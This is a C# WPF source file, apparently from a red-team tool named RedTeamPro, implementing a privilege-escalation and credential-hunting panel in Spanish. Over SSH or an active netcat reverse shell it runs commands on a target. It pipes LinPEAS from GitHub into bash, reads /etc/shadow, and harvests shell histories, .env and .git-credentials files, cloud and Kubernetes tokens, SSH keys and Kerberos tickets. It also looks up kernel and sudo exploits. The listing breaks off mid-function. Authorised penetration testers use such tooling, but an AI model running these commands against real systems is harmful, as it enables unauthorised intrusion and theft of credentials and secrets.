using System;
using System.IO;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Media;

namespace RedTeamPro.Views
{
    public partial class PrivEscView : UserControl
    {
        private CancellationTokenSource? _cts;
        private int _findings;

        private bool NcMode => RbNc.IsChecked == true;
        private string SshUser => TxtPrivSshUser.Text.Trim().IfEmpty2("root");
        private string SshHost => TxtPrivSshHost.Text.Trim();
        private string SshPort => TxtPrivSshPort.Text.Trim().IfEmpty2("22");
        private string SshPass => TxtPrivSshPass.Password;
        private bool HasSsh => !string.IsNullOrEmpty(SshHost);

        public PrivEscView()
        {
            InitializeComponent();
            Loaded += (_, _) =>
            {
                var t = App.Config.Target;
                if (!string.IsNullOrEmpty(t)) TxtPrivSshHost.Text = t;
                UpdateNcStatusUI();
            };
        }

        // ── Session mode handlers ─────────────────────────────────────
        private void RbSsh_Checked(object sender, RoutedEventArgs e)
        {
            try { MainWindow.Instance.ShellOutputTap = null; } catch { }
            if (PanelSshConnect != null) PanelSshConnect.Visibility = Visibility.Visible;
            if (TxtModeSubtitle != null) TxtModeSubtitle.Text = " — via SSH sobre el target";
            UpdateNcStatusUI();
        }

        private void RbNc_Checked(object sender, RoutedEventArgs e)
        {
            try { MainWindow.Instance.ShellOutputTap = line => AppendLine(line); } catch { }
            if (PanelSshConnect != null) PanelSshConnect.Visibility = Visibility.Collapsed;
            if (TxtModeSubtitle != null) TxtModeSubtitle.Text = " — usando NC Session activa";
            UpdateNcStatusUI();
        }

        private void UpdateNcStatusUI()
        {
            if (NcDot == null || TxtNcSessionStatus == null) return;
            bool active = false;
            try { active = MainWindow.Instance.ActiveShellProcess is { HasExited: false }; }
            catch { }
            NcDot.Fill = new SolidColorBrush(active
                ? Color.FromRgb(0x00, 0xFF, 0x88)
                : Color.FromRgb(0x2A, 0x3A, 0x4A));
            TxtNcSessionStatus.Text = active ? "● sesión NC activa" : "○ sin sesión NC";
            TxtNcSessionStatus.Foreground = new SolidColorBrush(active
                ? Color.FromRgb(0x00, 0xFF, 0x88)
                : Color.FromRgb(0x3A, 0x50, 0x60));
        }

        private bool ValidateTarget()
        {
            if (NcMode)
            {
                bool active = false;
                try { active = MainWindow.Instance.ActiveShellProcess is { HasExited: false }; }
                catch { }
                if (!active)
                {
                    AppendOut("[!] No hay sesión NC activa.\n    Ve a Netcat → inicia listener y espera una reverse shell.\n");
                    SetStatus("Sin sesión NC activa");
                    return false;
                }
                UpdateNcStatusUI();
                return true;
            }
            return ValidateSsh();
        }

        // ── SSH test / NC test ─────────────────────────────────────────
        private async void BtnTestSsh_Click(object sender, RoutedEventArgs e)
        {
            if (NcMode)
            {
                if (!ValidateTarget()) return;
                Start("Probando sesión NC con id...");
                try { await RunOnTarget("id && uname -a"); Done(); }
                catch (OperationCanceledException) { SetStatus("Cancelado"); }
                return;
            }
            if (!HasSsh) { AppendOut("[!] Introduce el host SSH\n"); return; }
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            SetStatus("Probando conexión SSH...");
            TxtOutput.Text = "";
            try
            {
                await RunOnTarget("id && uname -a");
                TxtSshStatus.Text = $"✓ {SshUser}@{SshHost}";
                TxtSshStatus.Foreground = new SolidColorBrush(Color.FromRgb(0x00, 0xFF, 0x88));
                SetStatus("SSH OK");
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── AUTO ENUM ─────────────────────────────────────────────────
        private async void BtnLinPeas_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Descargando y ejecutando LinPEAS en el target...");
            var cmd = "curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash 2>&1";
            try { await RunOnTarget(cmd); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSysInfo_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Recopilando información del sistema...");
            var cmd = @"echo '=== SISTEMA ===' && uname -a && echo '=== USUARIO ===' && id && whoami && echo '=== HOSTNAME ===' && hostname && echo '=== OS ===' && cat /etc/os-release 2>/dev/null | head -5 && echo '=== ENV ===' && env 2>/dev/null && echo '=== PATH ===' && echo $PATH && echo '=== USUARIOS ===' && cat /etc/passwd | grep -v nologin | grep -v false && echo '=== GRUPOS ===' && groups";
            try { await RunOnTarget(cmd); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnFullCheck_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            Start("Ejecutando análisis completo de PrivEsc en el target...");
            try
            {
                AppendSection("SISTEMA");
                await RunOnTarget("uname -a && id && hostname && cat /etc/os-release 2>/dev/null | head -5");
                AppendSection("SUDO");
                await RunOnTarget("sudo -l 2>&1");
                AppendSection("SUID BINARIES");
                await RunOnTarget("find / -perm -4000 -type f 2>/dev/null | head -30");
                AppendSection("CAPABILITIES");
                await RunOnTarget("getcap -r / 2>/dev/null");
                AppendSection("CRON JOBS");
                await RunOnTarget("crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null; cat /etc/crontab 2>/dev/null");
                AppendSection("WRITABLE PATHS");
                await RunOnTarget("find /etc /opt /srv /tmp /var -writable -type f 2>/dev/null | grep -v proc | head -20");
                AppendSection("LISTENING PORTS");
                await RunOnTarget("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null");
                AppendSection("SSH KEYS");
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'authorized_keys' 2>/dev/null | head -10");
                AppendSection("DOCKER / CONTAINERS");
                await RunOnTarget("id | grep docker; ls -la /var/run/docker.sock 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | head -5; ls /.dockerenv 2>/dev/null && echo 'DENTRO DE DOCKER' || echo 'No parece container'");
                AppendSection("NFS");
                await RunOnTarget("cat /etc/exports 2>/dev/null");
                AppendSection("PASSWORDS EN ARCHIVOS");
                await RunOnTarget(@"grep -rn -i 'password\|secret' /var/www /opt /home --include='*.php' --include='*.conf' --include='*.env' 2>/dev/null | grep -v Binary | head -20");

                AppendSection("CREDENTIAL HUNTING");
                await RunOnTarget("cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql|ssh|ftp|curl.*-u|wget.*pass' | head -15");
                await RunOnTarget("find / -maxdepth 4 -name '.env' -o -name '.git-credentials' -o -name '.netrc' 2>/dev/null | grep -v /proc | head -10");
                await RunOnTarget("find / -type f \\( -iname '*password*' -o -iname '*credential*' -o -iname '*.kdbx' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share/doc | grep -v /usr/share/man | head -15");
                await RunOnTarget("find / -name 'credentials' -path '*/.aws/*' -o -name '*.json' -path '*/.config/gcloud/*' -o -name 'accessTokens.json' 2>/dev/null | head -10");

                AppendSection("BACKUP & DB FILES");
                await RunOnTarget("find / -type f \\( -name '*.sql' -o -name '*.sql.gz' -o -name '*.bak' -o -name '*.old' -o -name '*.backup' -o -name '*.db' -o -name '*.sqlite' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -15");

                AppendSection("KERNEL EXPLOITS (searchsploit local)");
                var kernelRaw = await RunOnTargetCapture("uname -r 2>&1");
                kernelRaw = Services.WslService.StripAnsi(kernelRaw).Trim();
                AppendOut($"[*] Kernel del target: {kernelRaw}\n");
                var kshort = Regex.Match(kernelRaw, @"^\d+\.\d+").Value;
                if (!string.IsNullOrEmpty(kshort))
                    await RunLocally($"searchsploit linux kernel {kshort} 2>&1 | head -30");

                TxtFindings.Text = _findings > 0 ? $"⚠ {_findings} hallazgos" : "";
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── KERNEL ────────────────────────────────────────────────────
        private async void BtnKernel_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Kernel version del target...");
            try { await RunOnTarget("uname -a && cat /proc/version 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSploitKernel_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando exploits del kernel...");
            try
            {
                var kraw = await RunOnTargetCapture("uname -r 2>&1");
                kraw = Services.WslService.StripAnsi(kraw).Trim();
                AppendOut($"[*] Kernel: {kraw}\n");
                var ks = Regex.Match(kraw, @"^\d+\.\d+").Value;
                await RunLocally($"searchsploit linux kernel {ks} 2>&1");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SUDO ──────────────────────────────────────────────────────
        private async void BtnSudoL_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("sudo -l en el target...");
            try { await RunOnTarget("sudo -l 2>&1"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSudoVersion_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Versión de sudo en el target...");
            try
            {
                await RunOnTarget("sudo --version 2>&1");
                AppendSection("SEARCHSPLOIT SUDO (local)");
                var v = await RunOnTargetCapture("sudo --version 2>&1 | head -1");
                v = Services.WslService.StripAnsi(v).Trim();
                var m = Regex.Match(v, @"(\d+\.\d+[\.\d]*)");
                if (m.Success)
                {
                    AppendOut($"[*] Versión: {m.Value}\n");
                    await RunLocally($"searchsploit sudo {m.Value} 2>&1");
                }
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnGtfoBins_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("GTFOBins check en el target...");
            var gtfo = new[] { "vim","nano","less","more","find","awk","python","python3","perl","ruby","bash","sh","nmap","wget","curl","cp","mv","chmod","chown","tar","zip","unzip","nc","netcat","ssh","git","env","ftp","man","tee","dd","cat","head","tail" };
            try
            {
                AppendOut("[*] Comparando SUID/sudo con GTFOBins conocidos:\n");
                var suid  = await RunOnTargetCapture("find / -perm -4000 -type f 2>/dev/null");
                var sudol = await RunOnTargetCapture("sudo -l 2>/dev/null");
                foreach (var bin in gtfo)
                {
                    if (suid.Contains($"/{bin}") || sudol.Contains($"/{bin}") || sudol.Contains($" {bin}"))
                    {
                        AppendOut($"  [!] GTFOBin: {bin}  →  https://gtfobins.github.io/gtfobins/{bin}/\n");
                        _findings++;
                    }
                }
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SUID / CAPS ───────────────────────────────────────────────
        private async void BtnSuid_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando SUID en el target...");
            try { await RunOnTarget("find / -perm -4000 -type f 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSgid_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando SGID en el target...");
            try { await RunOnTarget("find / -perm -2000 -type f 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnCaps_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Capabilities del target...");
            try { await RunOnTarget("getcap -r / 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── CRON / WRITABLE ───────────────────────────────────────────
        private async void BtnCron_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Cron jobs del target...");
            try
            {
                await RunOnTarget("echo '--- crontab ---' && crontab -l 2>/dev/null; echo '--- /etc/crontab ---' && cat /etc/crontab 2>/dev/null; echo '--- cron.d ---' && ls -la /etc/cron.d/ 2>/dev/null");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnWritable_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Archivos escribibles...");
            try { await RunOnTarget("find /etc /opt /srv /var /usr/local -writable -type f 2>/dev/null | grep -v proc | grep -v /sys"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnWorldWrite_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("World-writable files...");
            try { await RunOnTarget("find / -perm -o+w -type f 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /dev | head -40"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SERVICES / NETWORK ────────────────────────────────────────
        private async void BtnPs_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Procesos...");
            try { await RunOnTarget("ps auxf 2>/dev/null || ps -ef 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnListenPorts_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Puertos en escucha...");
            try { await RunOnTarget("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnNfs_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("NFS...");
            try { await RunOnTarget("cat /etc/exports 2>/dev/null && showmount -e localhost 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── FILES / CREDS ─────────────────────────────────────────────
        private async void BtnSshKeys_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Claves SSH...");
            try
            {
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' -o -name 'authorized_keys' 2>/dev/null; find / -name '*.pem' -o -name '*.key' 2>/dev/null | grep -v proc | head -20");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnPasswd_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("/etc/passwd y shadow...");
            try
            {
                await RunOnTarget("cat /etc/passwd && echo '---SHADOW---' && cat /etc/shadow 2>/dev/null || echo '[!] shadow no accesible'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnFindPasswords_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando contraseñas en archivos...");
            try
            {
                await RunOnTarget(@"grep -rn -i 'password\|passwd\|secret\|api_key\|token' /var/www /opt /home /etc --include='*.php' --include='*.conf' --include='*.ini' --include='*.env' --include='*.yml' 2>/dev/null | grep -v Binary | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnDocker_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Docker / containers...");
            try
            {
                await RunOnTarget("id | grep docker; ls -la /var/run/docker.sock 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | head -5; ls /.dockerenv 2>/dev/null && echo 'DENTRO DE DOCKER' || echo 'No container'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── FILES BY USER ─────────────────────────────────────────────
        private async void BtnFilesByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Buscando ficheros propiedad de '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -100");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnRecentByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Ficheros modificados recientemente por '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f -mtime -30 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -80");
                AppendSection($"DIRECTORIOS CON ESCRITURA DE {user.ToUpper()}");
                await RunOnTarget($"find / -user {user} -type d -writable 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnExecByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Ejecutables propiedad de '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f -executable 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -60");
                AppendSection($"SCRIPTS DE {user.ToUpper()}");
                await RunOnTarget($"find / -user {user} -type f \\( -name '*.sh' -o -name '*.py' -o -name '*.pl' -o -name '*.rb' \\) 2>/dev/null | grep -v /proc | grep -v /sys | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── CREDENTIAL HUNTING (LinPEAS style) ───────────────────────
        private async void BtnFullCredHunt_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            Start("Full Credential Hunting (estilo LinPEAS)...");
            try
            {
                AppendSection("HISTORIALES DE COMANDOS");
                await RunOnTarget("cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql|ssh|ftp|curl.*-u|wget.*pass' | head -30");
                await RunOnTarget("cat /home/*/.mysql_history /root/.mysql_history 2>/dev/null | head -20");
                await RunOnTarget("cat /home/*/.psql_history /root/.psql_history 2>/dev/null | head -20");

                AppendSection("FICHEROS .ENV");
                await RunOnTarget("find / -name '.env' -o -name '.env.local' -o -name '.env.production' -o -name '.env.backup' 2>/dev/null | grep -v /proc | head -20");
                await RunOnTarget("cat /var/www/.env /var/www/*/.env /opt/*/.env /home/*/.env 2>/dev/null | grep -i -E 'pass|secret|key|token|database|db_' | head -20");

                AppendSection(".GIT-CREDENTIALS / .NETRC");
                await RunOnTarget("find / -name '.git-credentials' -o -name '.netrc' 2>/dev/null | grep -v /proc | head -10");
                await RunOnTarget("cat /home/*/.git-credentials /root/.git-credentials 2>/dev/null");
                await RunOnTarget("cat /home/*/.netrc /root/.netrc 2>/dev/null");

                AppendSection("CONFIG FILES (DB / WEB / APP)");
                await RunOnTarget(@"grep -rn -i 'password\|passwd\|db_pass\|db_password\|mysql_pwd\|pg_password' /var/www /opt /etc/apache2 /etc/nginx /etc/mysql /etc/postgresql --include='*.php' --include='*.conf' --include='*.ini' --include='*.yml' --include='*.yaml' --include='*.xml' --include='*.cfg' --include='*.cnf' --include='*.properties' 2>/dev/null | grep -v Binary | head -40");

                AppendSection("WP-CONFIG / DRUPAL / JOOMLA");
                await RunOnTarget("find / -name 'wp-config.php' -o -name 'settings.php' -o -name 'configuration.php' -o -name 'config.php' -o -name 'database.yml' -o -name 'database.php' 2>/dev/null | grep -v /proc | head -15");
                await RunOnTarget("cat $(find / -name 'wp-config.php' 2>/dev/null | head -1) 2>/dev/null | grep -i 'DB_' | head -10");

                AppendSection("SSH KEYS & CERTIFICATES");
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' -o -name 'id_dsa' -o -name '*.pem' -o -name '*.key' -o -name '*.p12' -o -name '*.pfx' 2>/dev/null | grep -v /proc | grep -v /sys | head -20");
                await RunOnTarget("find / -name 'authorized_keys' 2>/dev/null | head -10");

                AppendSection("CLOUD CREDENTIALS (AWS/AZURE/GCP)");
                await RunOnTarget("find / -name 'credentials' -path '*/.aws/*' -o -name 'config' -path '*/.aws/*' 2>/dev/null | head -5");
                await RunOnTarget("cat /home/*/.aws/credentials /root/.aws/credentials 2>/dev/null");
                await RunOnTarget("find / -name 'accessTokens.json' -o -name 'azureProfile.json' 2>/dev/null | head -5");
                await RunOnTarget("find / -name '*.json' -path '*/.config/gcloud/*' 2>/dev/null | head -5");

                AppendSection("KERBEROS TICKETS");
                await RunOnTarget("find /tmp -name 'krb5cc_*' -o -name '*.keytab' 2>/dev/null; find / -name '*.keytab' 2>/dev/null | head -10");

                AppendSection("BACKUP & DB DUMPS");
                await RunOnTarget("find / -name '*.sql' -o -name '*.sql.gz' -o -name '*.sql.bak' -o -name '*.dump' -o -name '*.bak' -o -name '*.old' -o -name '*.backup' 2>/dev/null | grep -v /proc | grep -v /sys | head -25");

                AppendSection("FICHEROS CON PASSWORDS EN NOMBRE");
                await RunOnTarget("find / -type f \\( -iname '*password*' -o -iname '*passwd*' -o -iname '*credential*' -o -iname '*secret*' -o -iname '*.kdbx' -o -iname '*vault*' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share/doc | grep -v /usr/share/man | head -25");

                AppendSection("PROCESOS CON CREDENCIALES VISIBLES");
                await RunOnTarget("ps auxwww 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql.*-p|ssh.*-i' | grep -v grep | head -15");

                AppendSection("/ETC INTERESANTES");
                await RunOnTarget("cat /etc/shadow 2>/dev/null | grep -v ':\\*:' | grep -v ':!:' | head -20");
                await RunOnTarget("cat /etc/security/opasswd 2>/dev/null; cat /etc/master.passwd 2>/dev/null");

                TxtFindings.Text = _findings > 0 ? $"⚠ {_findings} hallazgos" : "";
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnHistories_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Historiales de comandos...");
            try
            {
                await RunOnTarget("echo '=== BASH HISTORY ===' && cat /home/*/.bash_history /root/.bash_history 2>/dev/null | tail -50");
                AppendSection("MYSQL HISTORY");
                await RunOnTarget("cat /home/*/.mysql_history /root/.mysql_history 2>/dev/null | tail -30");
                AppendSection("PSQL HISTORY");
                await RunOnTarget("cat /home/*/.psql_history /root/.psql_history 2>/dev/null | tail -30");
                AppendSection("PYTHON HISTORY");
                await RunOnTarget("cat /home/*/.python_history /root/.python_history 2>/dev/null | tail -20");
                AppendSection("LESS / NANO / VIM HISTORY");
                await RunOnTarget("cat /home/*/.lesshst /root/.lesshst 2>/dev/null | tail -15; cat /home/*/.viminfo /root/.viminfo 2>/dev/null | grep -i pass | head -10; cat /home/*/.nano_history /root/.nano_history 2>/dev/null | tail -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnConfigCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando credenciales en config files...");
            try
            {
                AppendSection("WEB CONFIG FILES");
                await RunOnTarget(@"grep -rn -i 'password\|passwd\|db_pass\|secret_key\|api_key\|api_secret\|mysql_pwd' /var/www /opt /etc --include='*.php' --include='*.conf' --include='*.ini' --include='*.yml' --include='*.yaml' --include='*.xml' --include='*.cfg' --include='*.cnf' --include='*.properties' --include='*.json' --include='*.toml' 2>/dev/null | grep -v Binary | grep -v /usr/share/doc | head -50");
                AppendSection("DATABASE CONFIGS");
                await RunOnTarget("cat /etc/mysql/debian.cnf 2>/dev/null; cat /etc/mysql/my.cnf 2>/dev/null | grep -i pass; cat /etc/postgresql/*/main/pg_hba.conf 2>/dev/null; cat /etc/my.cnf 2>/dev/null | grep -i pass");
                AppendSection("TOMCAT / WILDFLY");
                await RunOnTarget("find / -name 'tomcat-users.xml' -o -name 'context.xml' 2>/dev/null | head -5; cat $(find / -name 'tomcat-users.xml' 2>/dev/null | head -1) 2>/dev/null | grep -i 'password\\|username'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnEnvGitCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando .env y .git-credentials...");
            try
            {
                AppendSection(".ENV FILES");
                await RunOnTarget("find / -maxdepth 5 -name '.env' -o -name '.env.*' 2>/dev/null | grep -v /proc | grep -v /sys | head -20");
                await RunOnTarget("for f in $(find / -maxdepth 5 -name '.env' 2>/dev/null | grep -v /proc | head -10); do echo \"=== $f ===\"; cat \"$f\" 2>/dev/null | grep -i -E 'pass|secret|key|token|database'; done");
                AppendSection(".GIT-CREDENTIALS");
                await RunOnTarget("find / -name '.git-credentials' 2>/dev/null | head -5; cat /home/*/.git-credentials /root/.git-credentials 2>/dev/null");
                AppendSection(".NETRC");
                await RunOnTarget("find / -name '.netrc' 2>/dev/null | head -5; cat /home/*/.netrc /root/.netrc 2>/dev/null");
                AppendSection("GPG KEYS");
                await RunOnTarget("find / -name '*.gpg' -o -name 'secring.*' 2>/dev/null | grep -v /proc | head -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnCloudCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando credenciales cloud...");
            try
            {
                AppendSection("AWS CREDENTIALS");
                await RunOnTarget("cat /home/*/.aws/credentials /root/.aws/credentials 2>/dev/null; cat /home/*/.aws/config /root/.aws/config 2>/dev/null");
                await RunOnTarget("env 2>/dev/null | grep -i -E 'AWS_|AMAZON_' | head -10");
                AppendSection("AZURE");
                await RunOnTarget("find / -name 'accessTokens.json' -o -name 'azureProfile.json' -o -name 'TokenCache.dat' 2>/dev/null | head -5");
                await RunOnTarget("env 2>/dev/null | grep -i 'AZURE_' | head -10");
                AppendSection("GCP");
                await RunOnTarget("find / -path '*/.config/gcloud/*' -name '*.json' 2>/dev/null | head -5");
                await RunOnTarget("env 2>/dev/null | grep -i -E 'GOOGLE_|GCLOUD_' | head -10");
                AppendSection("DOCKER CONFIG");
                await RunOnTarget("cat /home/*/.docker/config.json /root/.docker/config.json 2>/dev/null | grep -v '^$' | head -20");
                AppendSection("KUBERNETES");
                await RunOnTarget("cat /home/*/.kube/config /root/.kube/config 2>/dev/null | grep -i -E 'token|password|certificate-authority' | head -10");
                await RunOnTarget("find / -name 'kubeconfig' -o -name '.kubeconfig' 2>/dev/null | grep -v /proc | head -5");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnBackupDumps_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando backups y DB dumps...");
            try
            {
                AppendSection("SQL DUMPS");
                await RunOnTarget("find / -type f \\( -name '*.sql' -o -name '*.sql.gz' -o -name '*.sql.bak' -o -name '*.sql.zip' -o -name '*.dump' -o -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' \\) 2>/dev/null | grep -v /proc | grep -v /sys | head -25");
                AppendSection("BACKUP FILES");
                await RunOnTarget("find / -type f \\( -name '*.bak' -o -name '*.old' -o -name '*.backup' -o -name '*.orig' -o -name '*.save' -o -name '*.swp' -o -name '*~' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -25");
                AppendSection("COMPRESSED ARCHIVES");
                await RunOnTarget("find / -type f \\( -name '*.tar.gz' -o -name '*.tgz' -o -name '*.zip' -o -name '*.7z' -o -name '*.rar' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -25");
                AppendSection("KEEPASS / PASSWORD MANAGERS");
                await RunOnTarget("find / -type f \\( -name '*.kdbx' -o -name '*.kdb' -o -name '*.psafe3' -o -name '*.1pif' \\) 2>/dev/null | grep -v /proc | head -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SEARCHSPLOIT MANUAL (runs locally) ───────────────────────
        private async void BtnSploitManual_Click(object sender, RoutedEventArgs e)
        {
            var q = TxtSploitQuery.Text.Trim();
            if (string.IsNullOrEmpty(q)) { AppendOut("[!] Escribe un término de búsqueda.\n"); return; }
            Start($"searchsploit (local) {q}");
            try { await RunLocally($"searchsploit {q} 2>&1"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── Execution helpers ─────────────────────────────────────────

        // Runs cmd on target — via SSH or via active NC session
        private async Task RunOnTarget(string cmd)
        {
            if (NcMode)
            {
                var proc = MainWindow.Instance.ActiveShellProcess;
                if (proc == null) { AppendOut("[!] No hay sesión NC activa\n"); return; }

                var preview = cmd.Split('\n')[0].Length > 80 ? cmd.Split('\n')[0][..80] + "…" : cmd.Split('\n')[0];
                AppendOut($"[→ NC shell] {preview}\n");

                var marker = $"__PE_{DateTime.UtcNow.Ticks}__";
                var tcs    = new TaskCompletionSource();
                var ct     = _cts?.Token ?? CancellationToken.None;

                var prevTap = MainWindow.Instance.ShellOutputTap;
                MainWindow.Instance.ShellOutputTap = line =>
                {
                    prevTap?.Invoke(line);
                    if (line.Contains(marker) || ct.IsCancellationRequested)
                        tcs.TrySetResult();
                };

                MainWindow.Instance.SendToActiveShell($"{cmd}; echo '{marker}'");

                await Task.WhenAny(tcs.Task, Task.Delay(30_000));
                MainWindow.Instance.ShellOutputTap = prevTap;

                if (ct.IsCancellationRequested)
                    throw new OperationCanceledException(ct);
            }
            else
            {
                var sshCmd  = BuildSshCmd(cmd);
                var preview = cmd.Split('\n')[0].Length > 80 ? cmd.Split('\n')[0][..80] + "…" : cmd.Split('\n')[0];
                AppendOut($"[→ {SshUser}@{SshHost}] {preview}\n");
                await App.Tools.RunAsync(sshCmd, AppendLine, _cts!.Token);
            }
        }

        // Runs cmd on target and returns captured stdout
        private async Task<string> RunOnTargetCapture(string cmd)
        {
            if (NcMode)
            {
                var proc = MainWindow.Instance.ActiveShellProcess;
                if (proc == null) return "";

                var sb     = new StringBuilder();
                var marker = $"__PE_CAP_{DateTime.UtcNow.Ticks}__";
